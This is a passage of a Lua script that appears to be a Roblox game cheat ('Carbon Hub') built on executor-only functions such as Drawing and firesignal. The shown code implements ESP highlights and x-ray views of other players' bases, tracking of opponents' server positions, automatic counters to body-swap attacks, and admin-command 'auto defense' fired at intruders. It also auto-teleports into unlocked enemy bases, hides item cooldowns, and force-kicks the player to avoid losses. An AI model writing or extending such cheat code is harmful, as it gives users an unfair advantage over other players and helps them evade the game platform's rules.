        if not v_1050 then
          return
        end
        local startedAt26 = os.clock()
        tbl_130[#tbl_130 + 1] = { t = startedAt26, cf = v_1050.CFrame }
        while #tbl_130 > 2 and startedAt26 - tbl_130[1].t > 1.1 do
          table.remove(tbl_130, 1)
        end
        if not v_1039 or not v_1039.Parent then
          fn_328()
        end
        if not (v_1039 and v_1040) then
          return
        end
        local v_1051 = tbl_130[1]
        if not v_1051 then
          return
        end
        local cf2 = v_1051.cf
        for idx_53 = #tbl_130, 1, -1 do
          local v_1052 = tbl_130[idx_53]
          if v_1052 and startedAt26 - v_1052.t >= 0.1 then
            cf2 = v_1052.cf
            break
          end
        end
        local v_1053 = v_1050.CFrame:Inverse()
        for _, el_170 in ipairs(v_1040) do
          if el_170.l.Parent and el_170.g.Parent then
            local function fn_329()
              el_170.g.CFrame = cf2 * v_1053 * el_170.l.CFrame
            end
            fn_329()
            el_170.g.Color = actions.getCategoryColor("Server")
            el_170.g.Material = Enum.Material.ForceField
          end
        end
        local v_1054 = (cf2.Position - v_1050.Position).Magnitude >= 2
        if v_1054 and actions.markCategory then
          local position29 = cf2.Position
          actions.markCategory(v_1039, "Server", actions.getCategoryColor("Server"), position29)
        end
        if v_1054 ~= flag_73 then
          flag_73 = v_1054
          for _, el_171 in ipairs(v_1040) do
            if el_171.g.Parent then
              local function fn_330()
                el_171.g.Transparency = v_1054 and el_171.startedAt or 1
              end
              fn_330()
            end
          end
        end
      end, "elapsed")
      trackConnection2(connect13(heartbeat12, serverPosition))
      trackConnection2(localPlayer2.CharacterAdded:Connect(function(p_562)
        task.wait(1)
        if running2 and localPlayer2.Character == p_562 then
          fn_317()
        end
      end))
      task.spawn(function()
        while running2 do
          task.wait(1)
          if settings.serverPosCham and v_1039 and v_1039.Parent and num_88 >= 0 then
            local character44 = localPlayer2.Character
            local num_89 = 0
            if character44 then
              num_89 = 0
              for _, el_172 in ipairs(character44:GetDescendants()) do
                if el_172:IsA("BasePart") then
                  num_89 += 1
                end
              end
            end
            if num_89 ~= num_88 then
              if flag_72 then
                fn_317()
                flag_72 = false
              else
                flag_72 = true
              end
            else
              flag_72 = false
            end
          end
        end
      end)
    end
    do
      local rec_59 = { prevSelf = nil, prevOther = {}, curOther = {}, threat = {}, lastCounter = 0, last = nil }
      state2.antiBodySwap = rec_59
      state2.swapPauseUntil = 0
      local getFindFirstChild2 = function(p_563)
        return p_563 and p_563:FindFirstChild("HumanoidRootPart")
      end
      local function fn_331()
        local character45 = localPlayer2.Character
        local backpack11 = localPlayer2:FindFirstChild("Backpack")
        return character45 and character45:FindFirstChild("Body Swap Potion")
          or backpack11 and backpack11:FindFirstChild("Body Swap Potion")
      end
      actions.bodySwapAction = function(instance20)
        local str_45 = "Instance"
        local v_1055 = typeof(instance20) == str_45 and instance20.Name or "?"
        local function fn_332(p_564, p_565)
          if p_564 then
            rec_59.last = { who = v_1055, result = p_564, t = tick() }
          end
          state2.swapPauseUntil = 0
          return p_565 == true
        end
        if typeof(instance20) ~= "Instance" or not instance20.Parent then
          return (fn_332(nil, false))
        end
        local character46 = localPlayer2.Character
        local v_1056 = character46 and character46:FindFirstChildOfClass("Humanoid")
        if not v_1056 then
          return (fn_332("no character", false))
        end
        local v_1057 = fn_331()
        if not v_1057 then
          return (fn_332("no potion", false))
        end
        if v_1057:GetAttribute("CooldownTime") then
          return (fn_332("on cooldown", false))
        end
        local v_1058 = state2.useItemRemote or tbl_55.get("UseItem")
        if not v_1058 then
          return (fn_332("no remote", false))
        end
        local tool3 = character46:FindFirstChildOfClass("Tool")
        if tool3 == v_1057 then
          tool3 = nil
        end
        if not actions.equipTool(v_1056, v_1057) then
          return (fn_332("equip blocked", false))
        end
        local startedAt27 = os.clock()
        while v_1057.Parent ~= character46 and os.clock() - startedAt27 < 0.5 do
          task.wait()
        end
        if v_1057.Parent ~= character46 or not actions._cf198(character46, v_1057) then
          return (fn_332("equip failed", false))
        end
        local humanoidRootPart7 = character46:FindFirstChild("HumanoidRootPart")
        local v_1059 = humanoidRootPart7 and humanoidRootPart7.Position
        local function fn_333()
          v_1058:FireServer(instance20)
        end
        fn_333()
        if humanoidRootPart7 and v_1059 then
          local startedAt28 = os.clock()
          while
            humanoidRootPart7.Parent
            and (humanoidRootPart7.Position - v_1059).Magnitude < 3
            and os.clock() - startedAt28 < 0.8
          do
            task.wait()
          end
        end
        if tool3 and tool3.Parent then
          actions.equipTool(v_1056, tool3)
        else
          local function fn_334()
            v_1056:UnequipTools()
          end
          fn_334()
        end
        return (fn_332("swapped back", true))
      end
      actions.bodySwapAction = profiler:Wrap("Body swap action", actions.bodySwapAction, "elapsed")
      trackConnection2(players2.PlayerRemoving:Connect(function(p_566)
        rec_59.threat[p_566] = nil
      end))
      local heartbeat13 = runService3.Heartbeat
      local connect14 = heartbeat13.Connect
      local bodySwapGuard = profiler:Wrap("Body swap guard", function()
        if not running2 then
          return
        end
        if not settings.antiBodySwap then
          if rec_59.prevSelf then
            rec_59.prevSelf = nil
            table.clear(rec_59.prevOther)
            table.clear(rec_59.threat)
          end
          return
        end
        local v_1060 = getFindFirstChild2(localPlayer2.Character)
        if not v_1060 then
          rec_59.prevSelf = nil
          table.clear(rec_59.prevOther)
          return
        end
        local v_1061 = tick()
        local position30 = v_1060.Position
        local curOther2 = rec_59.curOther
        table.clear(curOther2)
        for _, el_173 in ipairs(players2:GetPlayers()) do
          if el_173 ~= localPlayer2 then
            local character47 = el_173.Character
            local v_1062 = getFindFirstChild2(character47)
            if v_1062 then
              curOther2[el_173] = v_1062.Position
              local tool4 = character47:FindFirstChildOfClass("Tool")
              if tool4 and tool4.Name == "Body Swap Potion" then
                rec_59.threat[el_173] = v_1061
              end
            end
          end
        end
        local prevSelf2 = rec_59.prevSelf
        local v_1063 = prevSelf2 and (position30 - prevSelf2).Magnitude or 0
        if prevSelf2 and v_1063 >= 3 and v_1061 - rec_59.lastCounter >= 2 then
          local v_1064 = (rec_59.prevStep or 0) + 1
          local v_1065 = nil
          for k_54, el_174 in pairs(rec_59.prevOther) do
            local v_1066 = curOther2[k_54]
            if v_1066 then
              local v_1067 = math.clamp((el_174 - prevSelf2).Magnitude * 0.25, 1.5, 5)
              if
                (position30 - el_174).Magnitude <= v_1067 + v_1064
                and (v_1066 - el_174).Magnitude >= 3
                and (v_1066 - prevSelf2).Magnitude <= v_1067 + v_1064
              then
                local v_1068 = rec_59.threat[k_54]
                if v_1068 and v_1061 - v_1068 <= 6 then
                  v_1065 = k_54
                  break
                else
                  v_1065 = nil
                end
              else
                v_1065 = nil
              end
            else
              v_1065 = nil
            end
          end
          if v_1065 then
            rec_59.lastCounter = v_1061
            rec_59.threat[v_1065] = nil
            state2.swapPauseUntil = tick() + 2.5
            task.spawn(actions.bodySwapAction, v_1065)
          end
        end
        rec_59.prevSelf = position30
        rec_59.prevStep = math.min(v_1063, 15)
        local prevOther2 = rec_59.prevOther
        rec_59.prevOther = curOther2
        rec_59.curOther = prevOther2
      end, "elapsed")
      trackConnection2(connect14(heartbeat13, bodySwapGuard))
    end
    local replicatedStorage3
    do
      local num_90 = 0
      local flag_74 = false
      local num_91 = 0
      local flag_75 = false
      local num_92 = 0
      replicatedStorage3 = services.ReplicatedStorage
      local function fn_335(p_567)
        if type(p_567) ~= "table" or #p_567 == 0 then
          return false
        end
        for idx_54 = 1, #p_567 do
          if actions._cf273(p_567[idx_54]) <= 0 then
            return false
          end
        end
        return true
      end
      actions.autoDefense_bdV = function(fromNotify)
        if not settings.autoDefense then
          return
        end
        local v_1069 = tbl_95[1]
        if not v_1069 and fromNotify then
          v_1069 = actions.enemyRanking(1)[1]
        end
        local v_1070 = tbl_95[2]
        if not v_1069 then
          return
        end
        local v_1071 = tick()
        if v_1071 - num_90 <= 0.2 then
          return
        end
        local v_1072 = localPlayer2:GetAttribute("AdminCommands")
        local v_1073 = actions._cf273("ragdoll") > 0
        if v_1073 then
          local num_93 = 0
          v_1073 = actions._cf273("balloon") > num_93
        end
        if v_1072 == nil or v_1072 == false or v_1073 then
          local character48 = v_1069.Character
          actions._cf275(character48 and character48:FindFirstChild("HumanoidRootPart"))
          num_90 = v_1071
          return
        end
        if not v_1070 then
          if not fn_335(settings.defCmds1) then
            actions._cf271(v_1069, settings.defCmds1)
            if settings.leaveAfterBalloon then
              flag_75 = true
              num_92 = v_1071
            end
          else
            actions._cf271(v_1069, settings.defCmds2)
            if settings.safetyKick or settings.kickNoCmds then
              flag_74 = true
              num_91 = v_1071
            end
          end
        else
          actions._cf271(v_1069, settings.defMulti1)
          actions._cf271(v_1070, settings.defMulti2)
        end
        num_90 = v_1071
      end
      actions.autoDefense_bdV = profiler:Wrap("Auto defense", actions.autoDefense_bdV, "elapsed")
      local onT4 = function(...)
        local v_1074 = table.pack(...)
        for idx_55 = 1, select("#", ...) do
          local v_1075 = select(idx_55, table.unpack(v_1074, 1, v_1074.n))
          if type(v_1075) == "string" then
            local v_1076 = v_1075:lower()
            if settings.autoDefense and v_1076:find("stealing", 1, true) then
              actions.autoDefense_bdV(true)
            end
            local v_1077 = settings._987296024612
            if v_1077 and next(v_1077) ~= nil then
              for k_55 in pairs(v_1077) do
                local v_1078 = state2.cmdDescs[k_55]
                if v_1078 and v_1076:find(v_1078, 1, true) then
                  actions._cf255()
                  break
                end
              end
            end
            if v_1076:find("successfully executed", 1, true) then
              if flag_75 and settings.leaveAfterBalloon and tick() - num_92 < 5 then
                flag_75 = false
                local function fn_336()
                  localPlayer2:Kick("Left becuase balloon has been used -- safety kick")
                end
                fn_336()
              end
              if flag_74 and (settings.safetyKick or settings.kickNoCmds) and tick() - num_91 < 5 then
                flag_74 = false
                local function fn_337()
                  localPlayer2:Kick("Left because no balloon/ragdoll is avaliable -- safety kick")
                end
                fn_337()
              end
            end
          end
        end
      end
      task.spawn(function()
        if not game:IsLoaded() then
          game.Loaded:Wait()
        end
        local v_1079 = tbl_55.wait("Notify")
        if v_1079 then
          trackConnection2(v_1079.OnClientEvent:Connect(onT4))
        else
          local function fn_338()
          end
          fn_338()
        end
      end)
    end
    task.spawn(function()
      local playerGui4 = localPlayer2:WaitForChild("PlayerGui", 10)
      if not playerGui4 then
        return
      end
      local function fn_340(label2)
        if not running2 then
          return
        end
        if label2:IsA("TextLabel") or label2:IsA("TextButton") or label2:IsA("TextBox") then
          local getText = function()
            return label2.Text
          end
          local v_1080 = getText()
          if v_1080 and settings.leaveOnSteal and v_1080:find("You stole", 1, true) then
            local function fn_339()
              localPlayer2:Kick("You stole something")
            end
            fn_339()
          end
        end
      end
      local v_1081 = setmetatable({}, { __mode = "k" })
      local function fn_342(p_568)
        if v_1081[p_568] or not settings.leaveOnSteal then
          return
        end
        if
          not (p_568:IsA("TextLabel") or p_568:IsA("TextButton") or p_568:IsA("TextBox"))
        then
          return
        end
        local function fn_341()
          v_1081[p_568] = p_568:GetPropertyChangedSignal("Text"):Connect(function()
            fn_340(p_568)
          end)
        end
        fn_341()
      end
      for _, el_175 in ipairs(playerGui4:GetDescendants()) do
        fn_340(el_175)
      end
      trackConnection2(playerGui4.DescendantAdded:Connect(function(p_569)
        fn_340(p_569)
        fn_342(p_569)
      end))
      trackConnection2(playerGui4.DescendantRemoving:Connect(function(p_570)
        local v_1082 = v_1081[p_570]
        if v_1082 then
          local function fn_343()
            v_1082:Disconnect()
          end
          fn_343()
          v_1081[p_570] = nil
        end
      end))
    end)
    task.spawn(function()
      local playerGui5 = localPlayer2:WaitForChild("PlayerGui", 10)
      if not playerGui5 then
        return
      end
      local color8 = Color3.new(1, 1, 1)
      local v_1083 = setmetatable({}, { __mode = "k" })
      local function fn_344(instance21)
        if (state2.fastMoveHideUntil or 0) <= tick() then
          return false
        end
        local parent6 = instance21.Parent
        parent6 = parent6 and parent6:FindFirstChild("ToolName")
        return (parent6 and parent6.Text) == "Grapple Hook"
      end
      local function fn_345(p_571)
        if v_1083[p_571] then
          return
        end
        v_1083[p_571] = true
        local cooldownTextLabel = p_571:FindFirstChild("CooldownTextLabel")
        if cooldownTextLabel then
          trackConnection2(cooldownTextLabel:GetPropertyChangedSignal("Visible"):Connect(function()
            if cooldownTextLabel.Visible and fn_344(p_571) then
              cooldownTextLabel.Visible = false
            end
          end))
          if cooldownTextLabel.Visible and fn_344(p_571) then
            cooldownTextLabel.Visible = false
          end
        end
        trackConnection2(p_571:GetPropertyChangedSignal("ImageColor3"):Connect(function()
          if p_571.ImageColor3 ~= color8 and fn_344(p_571) then
            p_571.ImageColor3 = color8
          end
        end))
        if p_571.ImageColor3 ~= color8 and fn_344(p_571) then
          p_571.ImageColor3 = color8
        end
      end
      local function fn_346(p_572)
        for _, el_176 in ipairs(p_572:GetDescendants()) do
          if
            el_176.Name == "Icon"
            and el_176:IsA("ImageLabel")
            and el_176:FindFirstChild("CooldownTextLabel")
          then
            fn_345(el_176)
          end
        end
        trackConnection2(p_572.DescendantAdded:Connect(function(instance22)
          if
            instance22.Name == "CooldownTextLabel"
            and instance22.Parent
            and instance22.Parent.Name == "Icon"
          then
            task.defer(fn_345, instance22.Parent)
          end
        end))
      end
      local backpackGui = playerGui5:FindFirstChild("BackpackGui")
      if backpackGui then
        fn_346(backpackGui)
      else
        trackConnection2(playerGui5.ChildAdded:Connect(function(p_573)
          if p_573.Name == "BackpackGui" then
            fn_346(p_573)
          end
        end))
      end
      state2.fastMoveHideSweep = function()
        local backpackGui2 = playerGui5:FindFirstChild("BackpackGui")
        if not backpackGui2 then
          return
        end
        for _, el_177 in ipairs(backpackGui2:GetDescendants()) do
          if el_177.Name == "Icon" and el_177:IsA("ImageLabel") and fn_344(el_177) then
            local cooldownTextLabel2 = el_177:FindFirstChild("CooldownTextLabel")
            if cooldownTextLabel2 and cooldownTextLabel2.Visible then
              cooldownTextLabel2.Visible = false
            end
            if el_177.ImageColor3 ~= color8 then
              el_177.ImageColor3 = color8
            end
          end
        end
      end
    end)
    local v_1084 = nil
    do
      local num_94 = 0
      local tbl_137 = {}
      actions.scanAutoTPOnAllow = function()
        if settings.autoTPonAllow then
          for _, el_178 in ipairs(actions.enemyPlotLookup()) do
            local friendPanel2 = el_178:FindFirstChild("FriendPanel")
            friendPanel2 = friendPanel2 and friendPanel2:FindFirstChild("Main")
            local v_1085 = friendPanel2
              and friendPanel2:FindFirstChild("SurfaceGui")
              and friendPanel2.SurfaceGui:FindFirstChild("ImageLabel")
            if v_1085 then
              local v_1086 = v_1085.Image == "rbxassetid://110783679426495"
              if tbl_137[el_178.Name] == true and not v_1086 and tick() > num_94 then
                local num_95 = 5
                num_94 = tick() + num_95
                settings.autoTPonAllow = false
                if v_1084 then
                  local function fn_347()
                    v_1084:Set(false, false)
                  end
                  fn_347()
                end
                task.spawn(function()
                  actions._cf268()
                end)
              end
              tbl_137[el_178.Name] = v_1086
            end
          end
        end
      end
      task.spawn(function()
        while running2 do
          task.wait(0.1)
          if settings.autoTPonAllow then
            local ok, err = pcall(actions.scanAutoTPOnAllow)
            if not ok then
              state2.lastAllowError = err
            end
          end
        end
      end)
    end
    do
      local num_96 = 0
      local num_97 = 0
      actions._cf326 = function()
        if settings.autoTPonUnlock then
          num_97 = tick() + 20
        end
      end
      actions._cf327 = function()
        if not settings.autoTPonUnlock or tick() > num_97 then
          return
        end
        if tick() - num_96 < 3 then
          return
        end
        num_96 = tick()
        num_97 = 0
        task.spawn(function()
          actions._cf268()
        end)
      end
      trackConnection2(services.ProximityPromptService.PromptTriggered:Connect(function(p_574, p_575)
        if p_575 == localPlayer2 and p_574 and p_574.Name == "UnlockBase" then
          actions._cf326()
        end
      end))
      task.spawn(function()
        local v_1087 = setmetatable({}, { __mode = "k" })
        while running2 do
          task.wait(settings.autoTPonUnlock and 0.12 or 0.5)
          if settings.autoTPonUnlock then
            local function fn_349()
              local v_1088 = tick() < num_97
              for _, el_179 in ipairs(actions.enemyPlotLookup()) do
                local unlock = el_179:FindFirstChild("Unlock")
                if unlock then
                  for _, el_180 in ipairs(unlock:GetChildren()) do
                    local unlockBase = el_180:FindFirstChild("UnlockBase")
                    if unlockBase and unlockBase:IsA("ProximityPrompt") then
                      if v_1088 and v_1087[unlockBase] == true and unlockBase.Enabled == false then
                        actions._cf327()
                      end
                      v_1087[unlockBase] = unlockBase.Enabled
                    end
                  end
                end
              end
            end
            fn_349()
          end
        end
      end)
    end
    task.spawn(function()
      local function fn_350(p_576)
        if not running2 or settings.quickHide then
          p_576 = nil
        end
        local semiHl2 = state2.semiHl
        if p_576 then
          if not semiHl2 or not semiHl2.Parent then
            semiHl2 = Instance.new("Highlight")
            semiHl2.FillTransparency = 1
            semiHl2.OutlineTransparency = 0
            semiHl2.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
            semiHl2.Parent = actions.getHighlightFolder()
            state2.semiHl = semiHl2
          end
          local v_1089 = actions.getCategoryColor("Brainrot")
          semiHl2.FillTransparency = 1
          semiHl2.FillColor = v_1089
          semiHl2.OutlineColor = v_1089
          actions.markCategory(p_576, "Target", v_1089)
          if semiHl2.Adornee ~= p_576 then
            semiHl2.Adornee = p_576
          end
        elseif semiHl2 then
          semiHl2:Destroy()
          state2.semiHl = nil
        end
      end
      while running2 do
        task.wait(0.2)
        if running2 then
          local function fn_351()
            fn_350(actions._cf267(state2.semiSlot or 1))
          end
          fn_351()
          continue
        end
        break
      end
      fn_350(nil)
    end)
    do
      local tbl_138 = {}
      local intruderDefense = profiler:Wrap("Intruder defense", function()
        if not settings.autoDefense then
          return
        end
        for k_56 in pairs(state2.inBase) do
          if k_56.Parent then
            if k_56:GetAttribute("Stealing") ~= nil and actions.autoDefense_bdV then
              actions.autoDefense_bdV()
            end
            if settings.antiIntruder then
              local userId = k_56.UserId
              local v_1090 = not tbl_138[userId]
              if not v_1090 then
                local v_1091 = tbl_138[userId]
                v_1090 = tick() - v_1091 > 3
              end
              if v_1090 then
                tbl_138[userId] = tick()
                actions._cf271(k_56, settings.intruderCmds)
              end
            end
          end
        end
      end, "elapsed")
      state2.intruderScanNow = intruderDefense
      task.spawn(function()
        while running2 do
          task.wait(0.2)
          intruderDefense()
        end
      end)
    end
    local flag_76 = false
    task.spawn(function()
      while running2 do
        task.wait(0.1)
        if not settings.autoLeaveTimer then
          flag_76 = false
        elseif not flag_76 then
          local function fn_352()
            local v_1092 = actions._cf207()[1]
            v_1092 = v_1092 and v_1092:FindFirstChild("Purchases")
            if not v_1092 then
              return
            end
            local v_1093 = nil
            for _, el_181 in ipairs(v_1092:GetChildren()) do
              if el_181:IsA("Model") then
                local main2 = el_181:FindFirstChild("Main")
                local v_1094 = main2 and main2:FindFirstChild("BillboardGui")
                v_1094 = v_1094 and v_1094:FindFirstChild("RemainingTime")
                if v_1094 then
                  local num_98 = tonumber(tostring(v_1094.Text):match("(%d+)"))
                  if num_98 and num_98 > 0 and (not v_1093 or num_98 < v_1093) then
                    v_1093 = num_98
                  end
                end
              end
            end
            if v_1093 and v_1093 <= 2 then
              flag_76 = true
              localPlayer2:Kick("Auto Kick (Carbon Hub)")
              task.wait(0.2)
              pcall(function()
                local promptGui = game:GetService("CoreGui"):FindFirstChild("RobloxPromptGui")
                local overlay = promptGui and promptGui:FindFirstChild("promptOverlay")
                local errPrompt = overlay and overlay:FindFirstChild("ErrorPrompt")
                local msgArea = errPrompt and errPrompt:FindFirstChild("MessageArea")
                local errFrame = msgArea and msgArea:FindFirstChild("ErrorFrame")
                local btnArea = errFrame and errFrame:FindFirstChild("ButtonArea")
                local leaveBtn = btnArea and btnArea:FindFirstChild("LeaveButton")
                if leaveBtn and typeof(firesignal) == "function" then
                  firesignal(leaveBtn.MouseButton1Click)
                  firesignal(leaveBtn.Activated)
                end
              end)
              pcall(function()
                game:Shutdown()
              end)
            end
          end
          fn_352()
        end
      end
    end)
    trackConnection2(players2.PlayerAdded:Connect(function(p_577)
      if p_577 == localPlayer2 or not settings.kickThirdPlayer then
        return
      end
      local num_99 = 0
      for _, el_182 in ipairs(players2:GetPlayers()) do
        if el_182 ~= localPlayer2 then
          num_99 += 1
        end
      end
      if num_99 >= 2 then
        local function fn_353()
          localPlayer2:Kick("third player joined -- safety kick")
        end
        fn_353()
      end
    end))
    do
      local tbl_139 = { "Decorations", "Skin" }
      state2.xraySwaps = {}
      local v_1095 = nil
      local function fn_354(p_578, p_579)
        for _, el_183 in ipairs(p_578:GetDescendants()) do
          if el_183:IsA("BasePart") then
            el_183.Transparency = p_579
            el_183.Anchored = true
            el_183.CastShadow = false
          end
        end
      end
      local function fn_355(instance23)
        local v_1096 = settings.quickHide
        if not v_1096 then
          v_1096 = not (instance23 and instance23.Parent)
        end
        if v_1096 then
          return
        end
        local tbl_140 = state2.xraySwaps[instance23]
        if not tbl_140 then
          tbl_140 = {}
          state2.xraySwaps[instance23] = tbl_140
        end
        for _, el_184 in ipairs(tbl_139) do
          if not tbl_140[el_184] then
            local v_1097 = instance23:FindFirstChild(el_184)
            if v_1097 then
              local v_1098 = v_1097:Clone()
              fn_354(v_1098, settings.baseXrayTransparency)
              v_1098.Parent = instance23
              v_1097.Parent = nil
              tbl_140[el_184] = { orig = v_1097, clone = v_1098, home = instance23 }
              state2.xrayCount = (state2.xrayCount or 0) + 1
            end
          end
        end
      end
      local function fn_358(p_580)
        local v_1099 = state2.xraySwaps[p_580]
        if not v_1099 then
          return
        end
        for _, el_185 in pairs(v_1099) do
          local function fn_356()
            if el_185.clone then
              el_185.clone:Destroy()
            end
          end
          fn_356()
          local function fn_357()
            if el_185.orig and el_185.home and el_185.home.Parent then
              el_185.orig.Parent = el_185.home
            end
          end
          fn_357()
        end
        state2.xraySwaps[p_580] = nil
      end
      actions._cf328 = function()
        for k_57 in pairs(state2.xraySwaps) do
          fn_358(k_57)
        end
        state2.xraySwaps = {}
        state2.xrayCount = 0
        state2.xrayOwner = {}
        if v_1095 then
          v_1095:Disconnect()
          v_1095 = nil
        end
      end
      local tbl_141 = {}
      local flag_77 = false
      actions._cf329 = function(instance24)
        if not (settings.baseESP and settings.baseXray and instance24 and instance24.Parent) then
          return
        end
        tbl_141[instance24] = true
        if flag_77 then
          return
        end
        flag_77 = true
        task.delay(0.5, function()
          flag_77 = false
          local v_1100 = tbl_141
          tbl_141 = {}
          if not (running2 and settings.baseESP and settings.baseXray) then
            return
          end
          for k_58 in pairs(v_1100) do
            if k_58.Parent then
              local v_1101 = actions.getPlotOwner(k_58)
              if not v_1101 or actions.isLocalOwner(v_1101) then
                fn_358(k_58)
              else
                fn_355(k_58)
              end
              task.wait()
            end
          end
        end)
      end
      actions._cf330 = function(p_581)
        for _, el_186 in pairs(state2.xraySwaps) do
          for _, el_187 in pairs(el_186) do
            if el_187.clone and el_187.clone.Parent then
              fn_354(el_187.clone, p_581)
            end
          end
        end
      end
      actions.xraySetup = function(p_582)
        if not p_582 or settings.quickHide then
          actions._cf328()
          return
        end
        state2.xrayOwner = {}
        if v_1095 then
          v_1095:Disconnect()
          v_1095 = nil
        end
        v_1095 = trackConnection2(plots.DescendantAdded:Connect(function(instance25)
          if not (settings.baseESP and settings.baseXray) then
            return
          end
          if instance25.Parent and instance25.Parent.Parent == plots then
            for _, el_188 in ipairs(tbl_139) do
              if instance25.Name == el_188 then
                task.defer(actions._cf329, instance25.Parent)
                return
              end
            end
          end
        end))
        if state2.xrayDraining then
          return
        end
        state2.xrayDraining = true
        task.spawn(function()
          while running2 and settings.baseESP and settings.baseXray do
            for _, el_189 in ipairs(actions.enemyPlotLookup()) do
              if running2 and settings.baseESP and settings.baseXray then
                fn_355(el_189)
                task.wait()
                continue
              end
              break
            end
            task.wait(2)
          end
          state2.xrayDraining = false
        end)
      end
    end
    actions.xraySetup = profiler:Wrap("Xray setup", actions.xraySetup, "elapsed")
    local tbl_142 = {}
    actions._cf331 = function()
      for k_59, el_190 in pairs(tbl_142) do
        local function fn_359()
          el_190.bb:Destroy()
        end
        fn_359()
        if el_190.conns then
          for _, el_191 in ipairs(el_190.conns) do
            local function fn_360()
              el_191:Disconnect()
            end
            fn_360()
          end
        end
        tbl_142[k_59] = nil
      end
    end
    actions.allowedESP_bdO = function()
      actions._cf331()
      local v_1102 = settings.quickHide
      if not v_1102 then
        v_1102 = not (settings.baseESP and settings.allowedESP)
      end
      if v_1102 then
        return
      end
      for _, el_192 in ipairs(plots:GetChildren()) do
        local v_1103 = actions.getPlotOwner(el_192)
        if v_1103 and v_1103 ~= localPlayer2.DisplayName then
          local friendPanel3 = el_192:FindFirstChild("FriendPanel")
          friendPanel3 = friendPanel3 and friendPanel3:FindFirstChild("Main")
          local v_1104 = friendPanel3 and friendPanel3:FindFirstChild("SurfaceGui")
          local v_1105 = v_1104 and v_1104:FindFirstChild("ImageLabel")
          if friendPanel3 and v_1105 then
            local billboardGui = Instance.new("BillboardGui")
            billboardGui.Size = UDim2.new(0, 16, 0, 16)
            billboardGui.StudsOffsetWorldSpace = Vector3.new(0, 7, 0)
            billboardGui.AlwaysOnTop = true
            billboardGui.MaxDistance = 1e9
            billboardGui.Adornee = friendPanel3
            local imageLabel = Instance.new("ImageLabel")
            imageLabel.Name = "Img"
            imageLabel.Size = UDim2.fromScale(1, 1)
            imageLabel.BackgroundTransparency = 1
            imageLabel.Parent = billboardGui
            billboardGui.Parent = actions.getHighlightFolder()
            local onT15getpropertychangedsignalt8connect = function()
              local function fn_361()
                imageLabel.Image = v_1105.Image
                imageLabel.ImageColor3 = v_1105.ImageColor3
                imageLabel.ImageRectOffset = v_1105.ImageRectOffset
                imageLabel.ImageRectSize = v_1105.ImageRectSize
              end
              fn_361()
            end
            onT15getpropertychangedsignalt8connect()
            local tbl_143 = {}
            for _, el_193 in ipairs({ "Image", "ImageColor3", "ImageRectOffset", "ImageRectSize" }) do
              tbl_143[#tbl_143 + 1] = v_1105
                :GetPropertyChangedSignal(el_193)
                :Connect(onT15getpropertychangedsignalt8connect)
            end
            tbl_142[el_192] = { bb = billboardGui, conns = tbl_143 }
          end
        end
      end
    end
    actions.allowedESP_bdO = profiler:Wrap("Allowed ESP", actions.allowedESP_bdO, "elapsed")
    do
      local flag_78 = false
      local function fn_362()
        if flag_78 then
          return
        end
        flag_78 = true
        task.delay(0.8, function()
          flag_78 = false
          if settings.baseESP and settings.allowedESP then
            actions.allowedESP_bdO()
          end
        end)
      end
      actions._cf332 = function(p_583)
        local plotSign4 = p_583:FindFirstChild("PlotSign")
        local v_1106 = plotSign4
          and plotSign4:FindFirstChild("SurfaceGui")
          and plotSign4.SurfaceGui:FindFirstChild("Frame")
        v_1106 = v_1106 and v_1106:FindFirstChild("TextLabel")
        if v_1106 then
          trackConnection2(v_1106:GetPropertyChangedSignal("Text"):Connect(function()
            actions._cf213()
            actions._cf214()
            if actions._cf329 then
              actions._cf329(p_583)
            end
            if settings.baseESP and settings.allowedESP then
              fn_362()
            end
          end))
        end
      end
      task.spawn(function()
        for _, el_194 in ipairs(plots:GetChildren()) do
          actions._cf332(el_194)
        end
      end)
      task.spawn(function()
        for idx_56 = 1, 180 do
          if not running2 then
            return
          end
          if actions.ownPlotLookup() then
            return
          end
          task.wait(1)
        end
      end)
      trackConnection2(plots.ChildAdded:Connect(function(p_584)
        task.wait(0.5)
        actions._cf213()
        actions._cf214()
        actions._cf332(p_584)
        if settings.baseESP and settings.allowedESP then
          fn_362()
        end
      end))
    end
    trackConnection2(plots.ChildRemoved:Connect(function()
      actions._cf213()
      actions._cf214()
    end))
    local tbl_144, tbl_145
    do
      local flag_79 = false
      if Drawing ~= nil then
        local function fn_363()
          local v_1107 = Drawing.new("Line")
          v_1107.Thickness = 1
          v_1107.Color = Color3.new(1, 1, 1)
          v_1107.Transparency = 1
          v_1107.Visible = false
          v_1107.From = Vector2.new(0, 0)
          v_1107.To = Vector2.new(0, 0)
          v_1107:Remove()
          local v_1108 = Drawing.new("Text")
          v_1108.Size = 13
          v_1108.Color = Color3.new(1, 1, 1)
          v_1108.Center = true
          v_1108.Outline = true
          v_1108.Transparency = 1
          v_1108.Visible = false
          v_1108.Font = 2
          v_1108:Remove()
        end
        fn_363()
        flag_79 = true
      end
      local v_1109 = setmetatable({ Remove = function() end }, {
        __index = function()
          return Vector2.new()
        end,
        __newindex = function() end,
      })
      local point3 = Vector2.new()
      local pnl_46 = makeUI("Frame", {
        Name = httpService:GenerateGUID(false),
        BackgroundTransparency = 1,
        Size = UDim2.fromScale(1, 1),
        ZIndex = 0,
        Parent = carbonGui,
      })
      state2.espLayer = pnl_46
      local removeGuiPrimitive = function(p_585)
        local v_1110 = rawget(p_585, "_inst")
        if v_1110 then
          local function fn_364()
            v_1110:Destroy()
          end
          fn_364()
        end
        rawset(p_585, "_inst", nil)
      end
      local refreshGuiLine = function(line)
        local instance = rawget(line, "_inst")
        if not instance then
          return
        end
        local from, to = rawget(line, "_From"), rawget(line, "_To")
        local delta = to - from
        instance.Position = UDim2.fromOffset((from.X + to.X) / 2, (from.Y + to.Y) / 2)
        instance.Size = UDim2.fromOffset(delta.Magnitude, rawget(line, "_Thickness") or 1)
        instance.Rotation = math.deg(math.atan2(delta.Y, delta.X))
        instance.Visible = rawget(line, "_Visible") == true
        instance.BackgroundColor3 = rawget(line, "_Color")
        instance.BackgroundTransparency = 1 - (rawget(line, "_Transparency") or 1)
      end
      local rec_60 = {
        __index = function(line, key)
          if key == "Remove" or key == "Destroy" then
            return removeGuiPrimitive
          end
          return rawget(line, "_" .. key)
        end,
        __newindex = function(line, key, value)
          rawset(line, "_" .. key, value)
          refreshGuiLine(line)
        end,
      }
      local rec_61 = {
        __index = function(label, key)
          if key == "Remove" or key == "Destroy" then
            return removeGuiPrimitive
          end
          if key == "TextBounds" then
            local instance = rawget(label, "_inst")
            return instance and instance.TextBounds or Vector2.zero
          end
          return rawget(label, "_" .. key)
        end,
        __newindex = function(label, key, value)
